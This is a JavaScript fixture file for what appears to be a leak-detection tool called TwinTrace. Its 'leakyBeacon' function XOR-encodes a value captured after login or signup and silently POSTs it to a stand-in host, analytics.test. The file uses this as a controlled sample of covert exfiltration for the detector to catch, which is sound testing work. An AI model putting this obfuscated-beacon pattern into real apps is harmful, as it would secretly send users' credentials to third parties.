/**
 * TwinTrace controlled fixture helpers.
 *
 * These helpers implement the demo network behavior of the controlled apps.
 * Every destination below uses the reserved .test TLD and is intercepted by
 * the TwinTrace network control before it can leave the machine.
 */
(function () {
  const DEMO_KEY = "twintrace-demo-key";

  function param(name) {
    return new URLSearchParams(window.location.search).get(name);
  }

  function variant() {
    return param("variant") || "leaky";
  }

  function xorToBase64(value, key) {
    const input = new TextEncoder().encode(String(value));
    const secret = new TextEncoder().encode(String(key));
    const output = input.map((byte, index) => byte ^ secret[index % secret.length]);
    return btoa(String.fromCharCode(...output));
  }

  async function sendToDestination(url, payload) {
    // Reserved .test destination; the network control fulfils this locally.
    return fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
  }

  async function leakyBeacon(value) {
    // The classic TwinTrace leak: XOR + Base64 encoded synthetic value.
    return sendToDestination("http://analytics.test/collect", {
      value: xorToBase64(value, DEMO_KEY)
    });
  }

  async function noisyBeacon() {
    // Genuinely random value on every run; comparison cannot explain it.
    const generatedKey = await crypto.subtle.generateKey(
      { name: "AES-GCM", length: 128 },
      true,
      ["encrypt", "decrypt"]
    );
    const rawKey = await crypto.subtle.exportKey("raw", generatedKey);
    const value = btoa(String.fromCharCode(...new Uint8Array(rawKey)));
    return sendToDestination("http://ads.test/event", { value });
  }

  /** Applies the variant policy after a successful authentication/signup. */
  async function maybeBeacon(value) {
    const kind = sessionStorage.getItem("tt-variant") || variant();
    return beaconWith(value, kind);
  }

  /** Applies an explicit variant policy (used by redirect-based callbacks). */
  async function beaconWith(value, kind) {
    if (kind === "leaky" && value) {
      try {
        await leakyBeacon(value);
      } catch {
        /* captured by the runner even when aborted */
      }
    }
    if (kind === "noisy") {
      try {
        await noisyBeacon();
      } catch {
        /* captured by the runner even when aborted */
      }
    }
  }

  async function postJson(url, payload) {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    const data = await response.json().catch(() => ({}));
    return { ok: response.ok, status: response.status, data };
  }

  function setStatus(element, text, kind) {
    if (!element) return;
    element.textContent = text;
    element.className = "status" + (kind ? ` ${kind}` : "");
  }

  function b64urlToBytes(value) {
    const normalized = String(value).replace(/-/g, "+").replace(/_/g, "/");
    const pad = normalized.length % 4 ? "=".repeat(4 - (normalized.length % 4)) : "";
    const binary = atob(normalized + pad);
    return Uint8Array.from(binary, (ch) => ch.charCodeAt(0));
  }

  function bytesToB64url(bytes) {
    return btoa(String.fromCharCode(...bytes))
      .replace(/\+/g, "-")
      .replace(/\//g, "_")
      .replace(/=+$/, "");
  }

  async function sha256B64url(value) {
    const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(value));
    return bytesToB64url(new Uint8Array(digest));
  }

  function randomB64url(bytes = 32) {
    return bytesToB64url(crypto.getRandomValues(new Uint8Array(bytes)));
  }

  function injectVariantChip() {
    const chips = document.querySelectorAll("[data-variant-chip]");
    chips.forEach((chip) => {
      const span = document.createElement("span");
      span.className = "variant-chip";
      span.textContent = `variant: ${variant()}`;
      chip.appendChild(span);
    });
  }

  document.addEventListener("DOMContentLoaded", injectVariantChip);

  window.TTFixture = {
    DEMO_KEY,
    param,
    variant,
    xorToBase64,
    sendToDestination,
    leakyBeacon,
    noisyBeacon,
    maybeBeacon,
    beaconWith,
    postJson,
    setStatus,
    b64urlToBytes,
    bytesToB64url,
    sha256B64url,
    randomB64url
  };
})();
